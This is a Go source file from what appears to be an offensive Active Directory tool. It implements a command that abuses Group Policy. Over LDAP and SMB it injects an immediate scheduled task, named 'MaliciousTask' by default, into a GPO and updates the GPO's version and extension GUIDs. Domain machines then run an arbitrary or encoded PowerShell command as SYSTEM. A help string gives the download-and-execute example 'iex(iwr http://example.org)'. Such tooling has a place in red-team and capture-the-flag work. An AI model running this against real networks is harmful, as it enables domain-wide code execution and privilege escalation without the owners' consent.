package cmd

import (
	"bytes"
	"encoding/base64"
	"fmt"
	"os"
	"strings"
	"time"

	"github.com/jsundin/go-adgpo/flightrecorder"
	"github.com/jsundin/go-adgpo/ldap"
	"github.com/jsundin/go-adgpo/smb"
	"github.com/jsundin/go-adgpo/task"
	"github.com/sirupsen/logrus"
	"github.com/spf13/cobra"
	"golang.org/x/text/encoding/unicode"
	"golang.org/x/text/transform"
)

type AddImmediateTaskFlags struct {
	GpoIdentifier string
	GpoType       string

	Name        string
	Description string
	Command     string
	Arguments   string
	Powershell  string
	Changed     string
	ElevateUser bool

	AllowDuplicatedTasks bool
	OverwriteTasks       bool

	FlightRecorderFile    string
	DisableFlightRecorder bool
}

var addImmediateTaskFlags AddImmediateTaskFlags

var addImmediateTaskCmd = &cobra.Command{
	Use:  "add",
	Args: cobra.ExactArgs(0),
	Run: func(cmd *cobra.Command, args []string) {
		if lvl, err := logrus.ParseLevel(globalFlags.LogLevel); err != nil {
			panic(err)
		} else {
			logrus.SetLevel(lvl)
		}

		if err := addImmediateTask(addImmediateTaskFlags, globalFlags); err != nil {
			logrus.Error(err)
			os.Exit(1)
		}
	},
}

func init() {
	addImmediateTaskCmd.InheritedFlags().SortFlags = false
	f := addImmediateTaskCmd.Flags()
	f.SortFlags = false

	f.StringVar(&addImmediateTaskFlags.GpoIdentifier, "gpo", "", "gpo identifier (id or name works fine)")
	f.StringVarP(&addImmediateTaskFlags.GpoType, "gpo-type", "t", "", "gpo type (should be MACHINE or USER)")

	f.StringVar(&addImmediateTaskFlags.Name, "name", "MaliciousTask", "task name")
	f.StringVar(&addImmediateTaskFlags.Description, "description", "Malicious Task", "task description")
	f.StringVarP(&addImmediateTaskFlags.Command, "cmd", "c", "", "command to execute")
	f.StringVarP(&addImmediateTaskFlags.Arguments, "arguments", "a", "", "command arguments")
	f.StringVarP(&addImmediateTaskFlags.Powershell, "powershell", "P", "", "override cmd and arguments with powershell (eg \"iex(iwr http://example.org)\")")
	f.StringVar(&addImmediateTaskFlags.Changed, "changed", "", "set a manual timestamp for the task (should be YYYY-MM-DD hh:mm:ss, but not verified)")
	f.BoolVar(&addImmediateTaskFlags.ElevateUser, "elevate-user", false, "run user task elevated (only valid for USER gpo-type)")
	f.BoolVar(&addImmediateTaskFlags.AllowDuplicatedTasks, "allow-duplicated-tasks", false, "set to allow adding tasks that already exist (\"bad idea mode\")")
	f.BoolVar(&addImmediateTaskFlags.OverwriteTasks, "overwrite", false, "set to always overwrite all existing tasks (\"ctf mode\")")

	f.StringVar(&addImmediateTaskFlags.FlightRecorderFile, "flightrecorder", "", "flightrecorder filename (defaults to \"flightrecorder-TIMESTAMP.json\")")
	f.BoolVar(&addImmediateTaskFlags.DisableFlightRecorder, "no-flightrecorder", false, "don't save flightrecorder data")

	rootCmd.AddCommand(addImmediateTaskCmd)
}

func addImmediateTask(flags AddImmediateTaskFlags, gflags GlobalFlags) error {
	fr := flightrecorder.New()
	flightrecorderFilename := flags.FlightRecorderFile
	if flightrecorderFilename == "" {
		flightrecorderFilename = time.Now().Format("flightrecorder-20060102150405.json")
	}
	if !flags.DisableFlightRecorder {
		logrus.Debugf("will save flightrecorder data to '%s'", flightrecorderFilename)
		defer fr.Save(flightrecorderFilename)
	} else {
		logrus.Debugf("flightrecorder data will not be saved")
	}

	if flags.GpoIdentifier == "" {
		return fmt.Errorf("no gpo identifier")
	}

	flags.GpoType = strings.ToUpper(flags.GpoType)
	if flags.GpoType != string(ldap.GpoTypeMachine) && flags.GpoType != string(ldap.GpoTypeUser) {
		return fmt.Errorf("illegal value for gpo-type: %s", flags.GpoType)
	}

	immediateTask, err := newImmediateTaskFromFlags(flags)
	if err != nil {
		return err
	}

	auth, err := gflags.GetAuthentication()
	if err != nil {
		return err
	}

	ldapRepo, rootDN, err := ldap.NewConnection(gflags.SecureLdap, gflags.LdapHost, gflags.LdapPort, auth, gflags.LdapSPN, gflags.LdapDebug)
	if err != nil {
		return fmt.Errorf("ldap connection failed: %s", err)
	}
	defer ldapRepo.Close()

	// 1. get gpo properties
	gpoProperties, err := ldapRepo.GetGpoProperties(rootDN, flags.GpoIdentifier, ldap.GpoType(flags.GpoType))
	if err != nil {
		return fmt.Errorf("failed to get gpo properties for '%s': %s", flags.GpoIdentifier, err)
	}
	if gpoProperties == nil {
		return fmt.Errorf("did not find a gpo matching '%s'", flags.GpoIdentifier)
	}
	fr.SetGPOInfo(gflags.LdapHost, gpoProperties.DN, gpoProperties.CN, gpoProperties.DisplayName, gpoProperties.VersioNumber)

	fileSysParts := strings.Split(gpoProperties.FileSysPath, "\\")
	smbHost := gflags.LdapHost
	smbShare := fileSysParts[3]
	smbPath := strings.Join(fileSysParts[4:], "\\")
	if gflags.SmbHost != "" && gflags.SmbHost != smbHost {
		logrus.Debugf("overriding smb host '%s' with '%s'", smbHost, gflags.SmbHost)
		smbHost = gflags.SmbHost
	}

	// 2. create task manifest xml
	smbRepo, err := smb.Mount(auth, smbHost, gflags.SmbPort, gflags.SmbSPN, smbShare)
	if err != nil {
		return fmt.Errorf("smb mount failed: %s", err)
	}
	defer smbRepo.Close()
	fr.SetSMBInfo(smbHost, smbShare)

	scheduledTasksDir, err := smbRepo.Mkdirs(fr, smbPath, flags.GpoType, "Preferences", "ScheduledTasks")
	if err != nil {
		return fmt.Errorf("failed to create required directories: %s", err)
	}
	scheduledTasksXmlFile := scheduledTasksDir + "\\ScheduledTasks.xml"

	newTasksGenerator := newScheduledTasksXmlGen(immediateTask)
	updateTasksGenerator := updateScheduledTasksXmlGen(immediateTask, flags.AllowDuplicatedTasks)
	if err := smbRepo.UploadFile(fr, scheduledTasksXmlFile, flags.OverwriteTasks, newTasksGenerator, updateTasksGenerator); err != nil {
		return fmt.Errorf("failed to upload file '%s': %s", scheduledTasksXmlFile, err)
	}

	// 3. update gpo
	newVersionNumber := gpoProperties.VersioNumber
	switch flags.GpoType {
	case string(ldap.GpoTypeUser):
		// TODO: from pygpoabuse, but why?
		// source: https://github.com/Hackndo/pyGPOAbuse/blob/master/pygpoabuse/gpo.py#L94
		// this seems more complicated? see https://serverfault.com/questions/400118/why-is-gpo-tool-reporting-a-gpo-version-mismatch-when-the-gpo-version-s-do-mat
		newVersionNumber += 56635

	case string(ldap.GpoTypeMachine):
		newVersionNumber++
	}

	newExtensionNames := gpoProperties.ExtensionNames.Parsed
	if newExtensionNames == nil {
		newExtensionNames = map[string][]string{}
	}
	newExtensionNames[ldap.GpoExtCoreGpoEngineGuid] = append(newExtensionNames[ldap.GpoExtCoreGpoEngineGuid], ldap.GpoExtScheduledTasksToolExtensionGuid)
	newExtensionNames[ldap.GpoExtScheduledTasksCseGuid] = append(newExtensionNames[ldap.GpoExtScheduledTasksCseGuid], ldap.GpoExtScheduledTasksToolExtensionGuid)
	if err := ldapRepo.UpdateGpoProperties(fr, gpoProperties.DN, newVersionNumber, gpoProperties.ExtensionNames, newExtensionNames); err != nil {
		return fmt.Errorf("failed to update gpo: %s", err)
	}

	return nil
}

func newScheduledTasksXmlGen(immediateTask *task.ImmediateTaskV2) func() ([]byte, error) {
	return func() ([]byte, error) {
		scheduledTasks := task.NewScheduledTasks(*immediateTask)
		return scheduledTasks.ToXML()
	}
}

func updateScheduledTasksXmlGen(immediateTask *task.ImmediateTaskV2, forceAppend bool) func([]byte) ([]byte, error) {
	return func(current []byte) ([]byte, error) {
		scheduledTasks := new(task.ScheduledTasks)
		if err := scheduledTasks.FromXML(current); err != nil {
			return nil, fmt.Errorf("failed to parsing existing xml: %s", err)
		}

		for _, it := range scheduledTasks.ImmediateTasks {
			if strings.EqualFold(it.Name, immediateTask.Name) {
				if !forceAppend {
					return nil, fmt.Errorf("immediate task '%s' already exists", it.Name)
				}
				logrus.Warnf("immediate task '%s' already exists, but will proceed anyway", it.Name)
				break
			}
		}

		// we are doing this with string substitution, as we don't trust the deserialization
		fragmentXml, err := immediateTask.ToXml()
		if err != nil {
			return nil, fmt.Errorf("could not render task fragment: %s", err)
		}
		tag := []byte("</ScheduledTasks>")

		updatedXml := bytes.ReplaceAll(current, tag, append(fragmentXml, append([]byte("\n"), tag...)...))
		return updatedXml, nil
	}
}

func newImmediateTaskFromFlags(flags AddImmediateTaskFlags) (*task.ImmediateTaskV2, error) {
	var runAs, logonType, principalLogonType string

	if flags.GpoType == string(ldap.GpoTypeMachine) {
		runAs = "NT AUTHORITY\\SYSTEM"
		logonType = "S4U"
		principalLogonType = "S4U"
	} else if flags.GpoType == string(ldap.GpoTypeUser) {
		logonType = "InteractiveToken"
		if flags.ElevateUser {
			runAs = "NT AUTHORITY\\SYSTEM"
			principalLogonType = "S4U"
		} else {
			runAs = "%LogonDomain%\\%LogonUser%"
			principalLogonType = "InteractiveToken"
		}
	}

	command := flags.Command
	arguments := flags.Arguments
	if flags.Powershell != "" {
		command = "powershell.exe"

		utfEncoded, _, err := transform.Bytes(
			unicode.UTF16(unicode.LittleEndian, unicode.IgnoreBOM).NewEncoder(),
			[]byte(flags.Powershell),
		)
		if err != nil {
			return nil, err
		}
		arguments = "-e " + base64.StdEncoding.EncodeToString(utfEncoded)
	}
	if command == "" {
		return nil, fmt.Errorf("no command provided")
	}

	changed := flags.Changed
	if changed == "" {
		changed = time.Now().Format("2006-01-02 15:04:05")
	}

	return task.NewImmediateTask(flags.Name, flags.Description, runAs, logonType, principalLogonType, command, arguments, changed)
}
